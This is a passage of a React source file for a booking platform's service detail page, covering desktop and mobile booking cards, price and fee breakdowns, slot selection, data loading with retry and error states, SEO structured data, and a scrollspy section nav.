                        className="fixed inset-0 z-10 cursor-default"
                        onClick={() => setFeeTipOpen(false)}
                      />
                      <div className="sd-fee-popover" role="dialog" aria-label="Price breakdown">
                        <p className="sd-fee-pop-title">Price breakdown</p>
                        <div className="sd-fee-line">
                          <span>Service price</span>
                          <strong>₹{Number(service.price).toLocaleString('en-IN')}</strong>
                        </div>
                        <div className="sd-fee-line">
                          <span>Platform fee</span>
                          <strong>₹{platformFee}</strong>
                        </div>
                        <div className="sd-fee-line">
                          <span>Tax (GST)</span>
                          <strong>₹{tax}</strong>
                        </div>
                        <div className="sd-fee-line sd-fee-total">
                          <span>Total</span>
                          <strong>₹{total.toLocaleString('en-IN', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}</strong>
                        </div>
                      </div>
                    </>
                  )}
                </div>
              )}
            </>
          )}
        </div>

        {/* Primary CTA */}
        <button type="button" onClick={onBookNow} className="sd-book-cta">
          <span>Book now</span>
          <MtArrowRightIcon size={15} />
        </button>

        {/* Guest policies agreement — directly under the CTA */}
        <p className="sd-policy-note">
          By proceeding, you agree to our{' '}
          <Link to="/terms">Guest Policies</Link>.
        </p>

        {/* Trust indicators — crisp single-line bullets */}
        <ul className="sd-trust-list">
          {vendor?.is_verified === true && (
            <li>
              <span className="sd-trust-ico"><MtVerifiedIcon size={16} /></span>
              <span>Verified host</span>
            </li>
          )}
          <li>
            <span className="sd-trust-ico"><MtClockIcon size={16} /></span>
            <span>Instant confirmation</span>
          </li>

          {/* Social proof — real all-time bookings, single official icon */}
          {service.total_bookings > 0 && (
            <li>
              <span className="sd-trust-ico">
                <img
                  src="/brand/ds/01-logo/icon/mt-icon-small-color.svg"
                  alt=""
                  aria-hidden="true"
                  className="sd-trust-camcal"
                  onError={(e) => { e.currentTarget.style.display = 'none'; }}
                />
              </span>
              <span>
                {Number(service.total_bookings).toLocaleString('en-IN')}{' '}
                {service.total_bookings === 1 ? 'booking' : 'bookings'}
              </span>
            </li>
          )}

          {/* Meeting mode / venue details — dynamic based on service.meeting_mode */}
          <li>
            <span className="sd-trust-ico">
              {isOffline ? <MtMapIcon size={16} /> : <MtMeetIcon size={16} />}
            </span>
            <span>
              {isOffline ? 'Venue details on booking' : 'Auto Google Meet link'}
            </span>
          </li>
        </ul>
      </div>
    </div>
  );
};

// ─── Mobile Full-Screen 100dvh Booking Card (< lg) ────────────────────────────
const MobileBookingScreen = ({
  sectionRef,
  service,
  vendor,
  rating = 0,
  slotDays = null,
  bookingFee = 0,
  bookingFeeBreakdown = { platformFee: 0, tax: 0 },
  onBookNow,
}) => {
  const priceOnRequest = service.price_on_request === true;
  const isFree = service.price === 0;
  const isOffline = service.meeting_mode === 'offline';
  const { platformFee = 0 } = bookingFeeBreakdown || {};
  const total = service.price + bookingFee;
  const modeLabel = isOffline ? 'In-person' : 'Google Meet';
  const subtitle = [vendor?.name ? `with ${vendor.name}` : null, modeLabel].filter(Boolean).join(' · ');
  const firstOpenDay = Array.isArray(slotDays) && slotDays.length > 0 ? slotDays[0] : null;
  const summary = serviceSummary(service).replace(/<[^>]*>/g, ' ').replace(/\s+/g, ' ').trim();
  // A tapped time chip is selected (filled maroon), not a jump: the CTA then books it.
  const [picked, setPicked] = useState(null);
  const pickedIso = picked && firstOpenDay?.dateStr ? wallClockToIso(firstOpenDay.dateStr, picked, firstOpenDay.timezone) : null;
  const bookPicked = () => (pickedIso ? onBookNow(pickedIso) : onBookNow());

  return (
    <section ref={sectionRef} className="lg:hidden sd-mobile-booking-section" aria-label="Booking summary">
      <div className="sd-mobile-booking-card">
        {/* 1. Top 16:9 thumbnail with duration + rating pills */}
        <div className="sd-mobile-booking-thumb">
          <img
            src={service.thumbnail_url || '/service-og-default.jpg'}
            alt={service.title}
            className="sd-booking-thumb-img"
          />
          {(service.duration > 0 || rating > 0) && (
            <div className="sd-booking-thumb-pills">
              {service.duration > 0 && (
                <span className="sd-thumb-duration-pill">
                  <MtClockIcon size={13} />
                  <span>{fmtDuration(service.duration)}</span>
                </span>
              )}
              {rating > 0 && (
                <span className="sd-thumb-rating-slot">
                  <RatingPill rating={rating} />
                </span>
              )}
            </div>
          )}
        </div>

        {/* 2. Mobile body */}
        <div className="sd-mobile-booking-body">
          <div>
            <h2 className="sd-mobile-booking-title">{service.title}</h2>
            {subtitle && <p className="sd-mobile-booking-sub">{subtitle}</p>}
            {/* Short description, clamped to 3 lines in CSS (full text stays in the DOM). */}
            {summary && <p className="sd-mobile-booking-desc" data-testid="sd-mobile-booking-desc">{summary}</p>}
          </div>

          {/* Next open rose-blush slots preview */}
          {slotDays === null ? (
            <div className="sd-slots-skeleton-row">
              {[0, 1].map((i) => <div key={i} className="sd-slots-skeleton animate-pulse" />)}
            </div>
          ) : firstOpenDay ? (
            <div className="sd-mobile-slots-block">
              <div className="sd-mobile-slots-head">
                <span>Next open · {dayLabel(firstOpenDay.date)}, {shortDate(firstOpenDay.date)}</span>
                <button type="button" onClick={onBookNow} className="sd-slots-all">View all →</button>
              </div>
              <div className="sd-slot-pills">
                {firstOpenDay.slots.map((t) => (
                  <button
                    key={t}
                    type="button"
                    onClick={() => setPicked((cur) => (cur === t ? null : t))}
                    aria-pressed={picked === t}
                    className={`sd-slot-pill${picked === t ? ' is-selected' : ''}`}
                  >
                    {fmt12(t)}
                  </button>
                ))}
              </div>
            </div>
          ) : null}

          {/* Clean inline price breakdown card. A free service has nothing to break
              down: the footer already says "Free", so the box is dropped. */}
          {!isFree && <div className="sd-mobile-price-box">
            {priceOnRequest ? (
              <div className="sd-mobile-price-row">
                <span>Session fee</span>
                <strong>Price on request</strong>
              </div>
            ) : (
              <>
                <div className="sd-mobile-price-row">
                  <span>Service</span>
                  <strong>₹{Number(service.price).toLocaleString('en-IN')}</strong>
                </div>
                {platformFee > 0 && (
                  <div className="sd-mobile-price-row">
                    <span>Platform fee &amp; GST</span>
                    <strong>₹{Number(bookingFee).toFixed(2)}</strong>
                  </div>
                )}
                <div className="sd-mobile-price-row sd-mobile-price-total">
                  <span>Total</span>
                  <strong>
                    {platformFee > 0
                      ? `₹${total.toLocaleString('en-IN', { minimumFractionDigits: 2, maximumFractionDigits: 2 })}`
                      : `₹${Number(service.price).toLocaleString('en-IN')}`}
                  </strong>
                </div>
              </>
            )}
          </div>}

          {/* 4 concise 1-line trust bullets */}
          <ul className="sd-mobile-trust-list">
            {vendor?.is_verified === true && (
              <li>
                <span className="sd-trust-ico"><MtVerifiedIcon size={15} /></span>
                <span>Verified host</span>
              </li>
            )}
            <li>
              <span className="sd-trust-ico"><MtClockIcon size={15} /></span>
              <span>Instant confirmation</span>
            </li>
            {service.total_bookings > 0 && (
              <li>
                <span className="sd-trust-ico">
                  <img
                    src="/brand/ds/01-logo/icon/mt-icon-small-color.svg"
                    alt=""
                    aria-hidden="true"
                    className="sd-trust-camcal"
                    onError={(e) => { e.currentTarget.style.display = 'none'; }}
                  />
                </span>
                <span>
                  {Number(service.total_bookings).toLocaleString('en-IN')}{' '}
                  {service.total_bookings === 1 ? 'booking' : 'bookings'}
                </span>
              </li>
            )}
            <li>
              <span className="sd-trust-ico">
                {isOffline ? <MtMapIcon size={15} /> : <MtMeetIcon size={15} />}
              </span>
              <span>{isOffline ? 'Venue details on booking' : 'Auto Google Meet link'}</span>
            </li>
          </ul>

          <p className="sd-mobile-booking-policy">
            By proceeding, you agree to our <Link to="/terms">Guest Policies</Link>.
          </p>
        </div>

        {/* 3. Built-in bottom footer bar inside the 100dvh card */}
        <div className="sd-mobile-booking-footer">
          <div className="sd-mobile-footer-price">
            {priceOnRequest ? (
              <div className="sd-mobile-footer-amount sd-mobile-footer-amount--request">Price on request</div>
            ) : isFree ? (
              <>
                <div className="sd-mobile-footer-amount">Free</div>
                <div className="sd-mobile-footer-sub">No extra fees</div>
              </>
            ) : (
              <>
                <div className="sd-mobile-footer-amount">₹{Number(service.price).toLocaleString('en-IN')}</div>
                <div className="sd-mobile-footer-sub">
                  {bookingFee > 0 ? `Total ₹${total.toLocaleString('en-IN', { minimumFractionDigits: 2, maximumFractionDigits: 2 })} incl. fee` : 'Total incl. fee'}
                </div>
              </>
            )}
          </div>
          <button type="button" onClick={bookPicked} className="sd-mobile-footer-cta">
            <span>{picked ? `Book ${fmt12(picked)}` : 'Book now'}</span>
            <MtArrowRightIcon size={15} />
          </button>
        </div>
      </div>
    </section>
  );
};

// ─── Main Component ───────────────────────────────────────────────────────────

export default function ServiceDetail() {
  const { profileSlug, serviceSlug } = useParams();
  const navigate  = useNavigate();
  // Build-time copy baked into the prerendered HTML → real content on the first
  // frame; the fetch below refreshes it (slots are never baked — always live).
  const seedPath = `/services/public/${profileSlug}/${serviceSlug}`;
  const [data, setData]     = useState(() => prerendered(seedPath) || null);
  const [loading, setLoading] = useState(() => !prerendered(seedPath));
  const [error, setError]   = useState('');
  // Not-found state gets the stripped minimal footer, header kept.
  useMinimalFooter(!loading && (!!error || !data));
  useServiceChrome(loading || (!error && !!data));
  const [activeSection, setActiveSection] = useState('');
  const sectionNavRef = useRef(null);
  const sectionLinkRefs = useRef({});
  const scrollspyPauseUntilRef = useRef(0);
  const mobileBookingRef = useRef(null);
  const [mobileBookingInView, setMobileBookingInView] = useState(false);
  const previewSlotDays = usePreviewSlots(data?.vendor?.id, data?.service?.id);

  // Desktop sidebar polish: collapse the booking-card thumbnail once the reader
  // scrolls past the top 5% of the page (passive scroll listener), and honour
  // reduced-motion by skipping the collapse transition.
  const heroEndRef = useRef(null);
  const [heroInView, setHeroInView] = useState(true);
  const [motionOK, setMotionOK] = useState(true);

  useEffect(() => {
    if (!data) return;
    const onScroll = () => {
      const scrollPct = window.scrollY / (document.documentElement.scrollHeight - window.innerHeight);
      setHeroInView(scrollPct < 0.05);
    };
    onScroll();
    window.addEventListener('scroll', onScroll, { passive: true });
    return () => window.removeEventListener('scroll', onScroll);
  }, [data]);

  useEffect(() => {
    if (typeof window === 'undefined' || !window.matchMedia) return;
    const mq = window.matchMedia('(prefers-reduced-motion: reduce)');
    const update = () => setMotionOK(!mq.matches);
    update();
    mq.addEventListener?.('change', update);
    return () => mq.removeEventListener?.('change', update);
  }, []);

  // Scrollspy — highlight the section-nav link for whatever section is in view.
  useEffect(() => {
    const els = document.querySelectorAll('[data-section]');
    if (!els.length) return;
    const obs = new IntersectionObserver((entries) => {
      if (Date.now() < scrollspyPauseUntilRef.current) return;
      entries.forEach(e => { if (e.isIntersecting) setActiveSection(e.target.id); });
    }, { rootMargin: '-72px 0px -62% 0px', threshold: 0 });
    els.forEach(el => obs.observe(el));
    return () => obs.disconnect();
  }, [data, loading]);

  useEffect(() => {
    let alive = true;
    setError('');
    const applyTheme = (v) => applyProfileTheme(
      document.documentElement,
      isValidHex(v?.theme_color) ? v.theme_color : DEFAULT_THEME_COLOR,
    );
    const baked = prerendered(`/services/public/${profileSlug}/${serviceSlug}`);
    if (baked) { setData(baked); setLoading(false); applyTheme(baked.vendor); } else setLoading(true);
    // Only a real 404 means the service is gone → the noindex ErrorPage is correct.
    // Any OTHER failure (network/timeout, 5xx, or a 429/403 from an edge rate-limit
    // or IP guard) is transient: retry with a short backoff, then fall to the
    // non-noindex 'transient' state so a JS-rendering crawler that hit a transient
    // API failure doesn't noindex this live, prerendered page. See TransientError.
    const load = (attempt = 0) => {
      svcGetPublicByProfile(profileSlug, serviceSlug)
        .then(r => {
          if (!alive) return;
          setData(r.data);
          // Per-host theme → CSS vars consumed by the Book Slot CTAs
          const v = r.data?.vendor;
          applyProfileTheme(
            document.documentElement,
            isValidHex(v?.theme_color) ? v.theme_color : DEFAULT_THEME_COLOR,
          );
          // SEO (title/description/robots/canonical/OG/JSON-LD) is rendered
          // declaratively via <Seo> below, from the admin-managed fields.
          setLoading(false);
        })
        .catch((err) => {
          if (!alive) return;
          if (isNotFoundError(err)) { setError('notfound'); setLoading(false); return; }
          if (attempt < 2) { setTimeout(() => { if (alive) load(attempt + 1); }, 800 * (attempt + 1)); return; }
          if (!baked) setError('transient'); // baked copy stays on a transient failure
          setLoading(false);
        });
    };
    load();
    return () => { alive = false; };
  }, [profileSlug, serviceSlug]);

  // Clear host-specific --profile-accent* vars on unmount so a host's custom
  // accent doesn't leak onto non-profile pages after navigating away.
  useEffect(() => () => {
    const root = document.documentElement;
    PROFILE_THEME_VARS.forEach((prop) => root.style.removeProperty(prop));
  }, []);

  // Keep the active section pill centered horizontally inside the sticky nav.
  useEffect(() => {
    const nav = sectionNavRef.current;
    const link = activeSection ? sectionLinkRefs.current[activeSection] : null;
    if (!nav || !link || typeof nav.scrollTo !== 'function') return;
    const targetLeft = link.offsetLeft - (nav.clientWidth - link.offsetWidth) / 2;
    nav.scrollTo({ left: Math.max(0, targetLeft), behavior: motionOK ? 'smooth' : 'auto' });
  }, [activeSection, motionOK]);

  // Hide the floating mobile bottom CTA bar the moment the 100dvh Booking Card enters view.
  useEffect(() => {
    const el = mobileBookingRef.current;
    if (!el || typeof IntersectionObserver === 'undefined') return undefined;
    const obs = new IntersectionObserver(
      (entries) => {
        const entry = entries[0];
        if (entry) setMobileBookingInView(entry.isIntersecting);
      },
      { threshold: 0.12 },
    );
    obs.observe(el);
    return () => obs.disconnect();
  }, [data, loading]);

  if (loading) return (
    <div className="min-h-screen flex items-center justify-center bg-cream">
      <SlotPulse size={48} label="Loading service" />
    </div>
  );

  // A transient failure must NOT noindex a live, prerendered service page — use the
  // non-noindex fallback. A genuinely gone service (404, or an empty payload) still
  // renders the branded noindex ErrorPage, avoiding the thin-200 "soft 404".
  if (error === 'transient') return <TransientError message="This service didn’t load. Please try again." />;
  // A 404 may just be an OLD username: RenamedHostRedirect sends /old/<service>
  // to /new/<service>, else shows the real 404.
  if (error === 'notfound') return <RenamedHostRedirect username={profileSlug}><ErrorPage code={404} /></RenamedHostRedirect>;
  if (!data) return <ErrorPage code={404} />;

  const { service, vendor, totalServices, totalBookings, reviews, avgRating, ratingBreakdown, bookingFee, bookingFeeBreakdown, moreServices } = data;

  const handleBookNow = (slotIso) => {
    // Navigate to /:profileSlug/booking/:serviceSlug — with ?slot=<UTC ISO> when the
    // guest already picked a time chip (ServiceBooking pre-selects it, then re-checks).
    const pSlug = vendor?.username || profileSlug;
    if (pSlug && service?.slug) {
      const q = typeof slotIso === 'string' ? `?slot=${encodeURIComponent(slotIso)}` : '';
      navigate(`/${pSlug}/booking/${service.slug}${q}`);
    }
  };

  // Host-authored FAQ wins; otherwise a data-derived templated FAQ so the page (and
  // its FAQPage schema) always carries real, extractable Q&A. Same rule server-side
  // (prerenderController + pageContentModel) so bot HTML matches what guests see.
  // Rows come as {question,answer} OR {q,a} (seeded/demo services use the short keys;
  // the {q,a} rows rendered as a blank FAQ card). Normalise both and drop blank rows,
  // exactly like server pageContentModel.serviceFaqs; nothing real left → generated set.
  const authoredFaqs = (Array.isArray(service.faqs) ? service.faqs : [])
    .map((f) => ({ question: String(f?.question || f?.q || '').trim(), answer: String(f?.answer || f?.a || '').trim() }))
    .filter((f) => f.question && f.answer);
  const faqs = authoredFaqs.length ? authoredFaqs : serviceFaqs({ service, vendor });
  const hasFAQs = faqs.length > 0;
  const hasDeliverables = (service.included_items?.length || 0) + (service.excluded_items?.length || 0) > 0;

  // Hero trust signals (derived from existing data — no schema change)
  // Real visible reviews only. services.rating / total_reviews are written by seed
  // scripts alone (nothing maintains them), so falling back to them put seeded stars
  // into the page and its aggregateRating JSON-LD (search readiness P0, 2026-12-10).
  const rating      = (reviews?.length && avgRating) || 0;
  const reviewCount = reviews?.length || 0;
  const bookings    = service.total_bookings || 0;
  // Bestseller heuristic: proven volume + high rating
  const isBestseller = bookings >= 10 && rating >= 4.5;

  // Admin-managed SEO → head tags + Service JSON-LD (canonical derived from URL).
  const seo = resolveServiceSeo({ service, vendor, siteUrl: SEO_SITE });
  const jsonLd = [serviceGraphJsonLd({
    service, vendor, siteUrl: SEO_SITE, avgRating: rating, reviewCount,
    faqs: faqs.length ? faqs.map(f => ({ q: f.question, a: f.answer })) : [],
  })];

  // Scrolling sections (replaces tabs). Optional sections appear only when they
  // carry content, so no empty section/nav item is ever shown.
  const sections = [
    { id: 'overview', label: 'Overview', heading: `Overview about ${service.title}`,
      node: <OverviewTab html={service.long_description || service.description} /> },
    hasDeliverables && { id: 'deliverables', label: 'Deliverables', heading: 'Deliverables',
      node: <DeliverablesTab included={service.included_items} excluded={service.excluded_items} /> },
    { id: 'host', label: 'Host', heading: 'Host',
      node: (
        <>
          <HostTab vendor={vendor} totalServices={totalServices} totalBookings={totalBookings} rating={rating} onBook={handleBookNow} />
          <AvailableSlotsPreview days={previewSlotDays} onViewAll={handleBookNow} />
          {vendor?.username && moreServices?.length > 0 && <MoreFromHost vendor={vendor} services={moreServices} />}
        </>
      ) },
    hasFAQs && { id: 'faq', label: 'FAQ', count: faqs.length, heading: `Questions about ${service.title}`,
      node: <FAQTab faqs={faqs} /> },
    service.important_note && { id: 'notes', label: 'Important Notes', heading: 'Important Notes',
      node: <ImportantNotes text={service.important_note} /> },
    { id: 'reviews', label: 'Reviews', count: reviews?.length || 0, heading: 'Reviews',
      node: <ReviewsTab reviews={reviews} avgRating={avgRating} ratingBreakdown={ratingBreakdown} /> },
  ].filter(Boolean);

  // Smooth-scroll to a section, offsetting the sticky header + sticky section nav.
  // Briefly pauses scrollspy (~500ms) while the smooth vertical scroll lands.
  const scrollToSection = (id) => {
    const el = document.getElementById(id);
    if (!el) return;
    scrollspyPauseUntilRef.current = Date.now() + 500;
    const top = el.getBoundingClientRect().top + window.scrollY - 116;
    window.scrollTo({ top, behavior: motionOK ? 'smooth' : 'auto' });
    setActiveSection(id);
  };
  const scrollToMobileBooking = () => {
    const el = mobileBookingRef.current;
    if (!el) return;
    const top = el.getBoundingClientRect().top + window.scrollY - 56;
    window.scrollTo({ top: Math.max(0, top), behavior: motionOK ? 'smooth' : 'auto' });
  };
  const currentSection = activeSection || sections[0]?.id || '';

  return (
    <div className="min-h-screen bg-canvas relative">
      <Seo {...seo} jsonLd={jsonLd} />
      {/* ── Above-the-fold backdrop — flat brand-maroon field with a tone-on-tone
           slot pattern (open = marigold, booked = maroon + pink dot) and one ee
           thread bleeding off the bottom-right. Host theme colour stays off the
           hero; it paints CTAs/badges only. ── */}
      <div aria-hidden data-bg-band
        className="pointer-events-none absolute inset-x-0 top-0 h-[34rem] sm:h-[30rem] overflow-hidden z-[1] bg-maroon">

        {/* ── Slot pattern — right-biased booking-slot pills, faded ── */}
        <svg className="absolute inset-0 h-full w-full opacity-60" viewBox="0 0 1200 520"
          preserveAspectRatio="xMaxYMid slice" fill="none">
          <defs>
            <linearGradient id="slot-fade" x1="0" y1="0" x2="0" y2="1">
              <stop offset="0%" stopColor="#fff" stopOpacity="1"/>
              <stop offset="70%" stopColor="#fff" stopOpacity="0.35"/>
              <stop offset="100%" stopColor="#fff" stopOpacity="0"/>
            </linearGradient>
            <mask id="slot-mask"><rect width="1200" height="520" fill="url(#slot-fade)"/></mask>
          </defs>
          <g mask="url(#slot-mask)">
            <rect x="760" y="56" width="150" height="46" rx="20" fill="none" stroke="var(--mt-pink)" strokeWidth="1.5" opacity="0.5"/>
            <rect x="936" y="56" width="110" height="46" rx="20" fill="none" stroke="var(--mt-pink)" strokeWidth="1.5" opacity="0.32"/>
            <rect x="820" y="128" width="130" height="46" rx="20" fill="none" stroke="var(--mt-marigold)" strokeWidth="1.5" opacity="0.6"/>
            <rect x="978" y="128" width="92" height="46" rx="20" fill="var(--mt-maroon-dark)"/>
            <circle cx="998" cy="151" r="4" fill="var(--mt-pink)"/>
            <rect x="700" y="200" width="118" height="46" rx="20" fill="none" stroke="var(--mt-pink)" strokeWidth="1.5" opacity="0.3"/>
            <rect x="846" y="200" width="150" height="46" rx="20" fill="none" stroke="var(--mt-pink)" strokeWidth="1.5" opacity="0.42"/>
            <rect x="1024" y="200" width="88" height="46" rx="20" fill="none" stroke="var(--mt-marigold)" strokeWidth="1.5" opacity="0.5"/>
            <rect x="768" y="272" width="112" height="46" rx="20" fill="none" stroke="var(--mt-pink)" strokeWidth="1.5" opacity="0.24"/>
            <rect x="908" y="272" width="146" height="46" rx="20" fill="var(--mt-maroon-dark)"/>
            <circle cx="928" cy="295" r="4" fill="var(--mt-pink)"/>
          </g>
        </svg>

        {/* ── ee thread — one per layout, bleeding off the bottom-right, behind content ── */}
        <img src="/brand/ds/02-ee/mt-ee-pink.svg" alt="" aria-hidden
          className="absolute bottom-0 right-0 w-[320px] max-w-[55%] translate-x-6 translate-y-6 opacity-[0.12]"/>
      </div>

      {/* ── HERO + Content — single container so sidebar starts under h1 ── */}
      <div className="app-container sd-page-container pb-8 relative z-10">
        {/* Breadcrumb */}
        <nav className="sd-breadcrumb text-xs text-blush font-medium" aria-label="Breadcrumb">
          <Link to="/" className="text-blush hover:text-white transition-colors">home</Link>
          <span className="mx-1">/</span>
          {vendor?.username && (
            <>
              <Link to={`/${vendor.username}`} className="text-blush hover:text-white transition-colors">{vendor.username}</Link>
              <span className="mx-1">/</span>
            </>
          )}
          <span className="text-white max-w-[120px] sm:max-w-[200px] truncate inline-block align-bottom">{service.slug || 'service'}</span>
        </nav>

        <div className="flex flex-col lg:flex-row gap-8">
          {/* ── LEFT: Hero + tabs ── */}
          <div className="flex-1 min-w-0">
            <section className="relative pb-6">

              {isBestseller && (
                <span className="mb-3 inline-flex items-center gap-1.5 rounded-full bg-pink px-3 py-1 text-xs font-bold text-maroon-dark">
                  <svg className="w-3.5 h-3.5" fill="currentColor" viewBox="0 0 20 20"><path d="M9.049 2.927c.3-.921 1.603-.921 1.902 0l1.07 3.292a1 1 0 00.95.69h3.462c.969 0 1.371 1.24.588 1.81l-2.8 2.034a1 1 0 00-.364 1.118l1.07 3.292c.3.921-.755 1.688-1.54 1.118l-2.8-2.034a1 1 0 00-1.175 0l-2.8 2.034c-.784.57-1.838-.197-1.539-1.118l1.07-3.292a1 1 0 00-.364-1.118L2.98 8.72c-.783-.57-.38-1.81.588-1.81h3.461a1 1 0 00.951-.69l1.07-3.292z"/></svg>
                  Bestseller
                </span>
              )}

              {/* Title — 110% of content column width */}
              <h1 className="text-4xl sm:text-5xl font-black text-white mb-4 leading-[1.1] tracking-tight" style={{ maxWidth: '110%' }}>
                {service.title}
              </h1>

              {/* Short description — 90% width */}
              {/* Skipped when it only repeats the title (G-3). */}
              {serviceSummary({ title: service.title, short_description: service.short_description }) && (
                <p className="text-base sm:text-lg text-blush mb-6 leading-relaxed" style={{ maxWidth: '90%' }}>{service.short_description}</p>
              )}

              {/* Meta — clock | meet/in-person | hosted by — single horizontal line + Important Notes pill */}
              <div className="flex flex-wrap items-center gap-x-4 gap-y-2 text-sm text-white/90">
                <span className="flex items-center gap-1.5">
                  <svg className="w-4 h-4 text-white/60" fill="none" stroke="currentColor" strokeWidth={1.8} viewBox="0 0 24 24"><circle cx="12" cy="12" r="10"/><path d="M12 6v6l4 2"/></svg>
                  {fmtDuration(service.duration)}
                </span>
                <span className="text-white/30">|</span>
                <span className="flex items-center gap-1.5">
                  {service.meeting_mode === 'offline'
                    ? <><svg className="w-4 h-4 text-white/60" fill="none" stroke="currentColor" strokeWidth={1.8} viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" d="M17.657 16.657L13.414 20.9a2 2 0 01-2.828 0l-4.243-4.243a8 8 0 1111.314 0z"/><circle cx="12" cy="11" r="2.5"/></svg>In-person</>
                    : <><svg className="w-4 h-4 text-white/60" fill="none" stroke="currentColor" strokeWidth={1.8} viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" d="M15 10l4.553-2.276A1 1 0 0121 8.618v6.764a1 1 0 01-1.447.894L15 14M5 18h8a2 2 0 002-2V8a2 2 0 00-2-2H5a2 2 0 00-2 2v8a2 2 0 002 2z"/></svg>Google Meet</>}
                </span>
                {vendor?.name && (
                  <>
                    <span className="text-white/30">|</span>
                    <span className="flex items-center gap-1.5">
                      <span>Hosted by</span>
                      {vendor.profile_image && (
                        <img src={vendor.profile_image} alt={vendor.name} className="w-[23px] h-[23px] rounded-full object-cover ring-1 ring-primary" />
                      )}
                      <Link to={`/${vendor.username}`} className="font-semibold text-white hover:text-pink transition-colors underline decoration-white/50 hover:decoration-white underline-offset-2">
                        {vendor.name}
                      </Link>
                    </span>
                  </>
                )}
              </div>
              {/* Sentinel — when this scrolls out of view, sidebar thumbnail collapses */}
              <div ref={heroEndRef} className="h-px" aria-hidden />
            </section>

            {/* Sections — sticky scrollspy nav + stacked panels (replaces tabs) */}
            <div className="bg-white border border-gray-200 rounded-2xl shadow-sm">
              {/* No overflow-hidden on this wrapper — it confines position:sticky to
                  the card box, which stops the nav from sticking. The sections
                  container below keeps the bottom rounding clipped instead. */}
              <nav ref={sectionNavRef} className="sd-section-nav" aria-label="Sections">
                {sections.map(s => {
                  const isActive = currentSection === s.id;
                  return (
                    <a
                      key={s.id}
                      ref={(el) => {
                        if (el) sectionLinkRefs.current[s.id] = el;
                        else delete sectionLinkRefs.current[s.id];
                      }}
                      href={`#${s.id}`}
                      data-nav-id={s.id}
                      aria-current={isActive ? 'true' : undefined}
                      onClick={(e) => { e.preventDefault(); scrollToSection(s.id); }}
                      className={`sd-section-nav-item${isActive ? ' is-active' : ''}`}
                    >
                      <span className="sd-section-nav-ico"><SectionNavIcon id={s.id} /></span>
                      <span>{s.label}</span>
                      {s.count > 0 && <span className="sd-section-nav-count">{s.count}</span>}
                    </a>
                  );
                })}
              </nav>
              <div className="divide-y divide-gray-100 overflow-hidden rounded-b-2xl">
                {sections.map(s => (
                  <section key={s.id} id={s.id} data-section className="scroll-mt-28 p-6">
                    <h2 className="mb-4 text-base font-bold text-gray-900">{s.heading}</h2>
                    {s.node}
                  </section>
                ))}
              </div>
            </div>
          </div>

          {/* ── RIGHT: Sticky sidebar (BookingCard only) ── */}
          <div className="hidden lg:block lg:w-[320px] flex-shrink-0">
            <div className="sticky top-20 flex flex-col gap-5">
              <BookingCard
                service={service}
                vendor={vendor}
                rating={rating}
                onBookNow={handleBookNow}
                bookingFee={bookingFee}
                bookingFeeBreakdown={bookingFeeBreakdown}
                compact={!heroInView}
                motionOK={motionOK}
              />
            </div>
          </div>
        </div>

        {/* ── Mobile (< lg): dedicated full-screen 100dvh Booking Card ── */}
        <MobileBookingScreen
          sectionRef={mobileBookingRef}
          service={service}
          vendor={vendor}
          rating={rating}
          slotDays={previewSlotDays}
          bookingFee={bookingFee}
          bookingFeeBreakdown={bookingFeeBreakdown}
          onBookNow={handleBookNow}
        />

        <PoweredByMeeticulous />
      </div>

      {/* ── Mobile: sticky bottom CTA bar (hides when 100dvh Booking Card enters view) ── */}
      <div
        aria-hidden={mobileBookingInView}
        className={`sd-floating-bar${mobileBookingInView ? ' is-hidden' : ''} lg:hidden fixed bottom-0 inset-x-0 z-40 flex items-center gap-3 bg-white border-t border-gray-200 shadow-[0_-4px_20px_rgba(0,0,0,0.06)] px-4 py-3 pb-[calc(0.75rem+env(safe-area-inset-bottom))]`}
      >
        <button
          type="button"
          onClick={scrollToMobileBooking}
          tabIndex={mobileBookingInView ? -1 : undefined}
          aria-label="Jump to full booking summary and price breakdown"
          className="sd-floating-price-trigger"
        >
          {service.price_on_request === true ? (
            <div className="text-base font-black text-gray-900 leading-none">Price on request</div>
          ) : service.price === 0 ? (
            <div className="text-xl font-black text-gray-900 leading-none">Free</div>
          ) : (
            <>
              <div className="flex items-baseline gap-1.5">
                <span className="text-xl font-black text-gray-900 leading-none">₹{Number(service.price).toLocaleString('en-IN')}</span>
              </div>
              {bookingFee > 0 && (
                <p className="text-[11px] text-gray-500 mt-0.5">+ ₹{bookingFee} Platform Fee (incl. GST)</p>
              )}
            </>
          )}
        </button>
        <button
          type="button"
          onClick={handleBookNow}
          tabIndex={mobileBookingInView ? -1 : undefined}
          className="flex-shrink-0 inline-flex items-center gap-2 rounded-full bg-maroon px-6 py-3 text-sm font-bold text-white transition-colors hover:bg-maroon-dark"
        >
          Book now
          <svg className="w-4 h-4" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path strokeLinecap="round" strokeLinejoin="round" strokeWidth={2} d="M13 7l5 5m0 0l-5 5m5-5H6"/></svg>
        </button>
      </div>
    </div>
  );
}
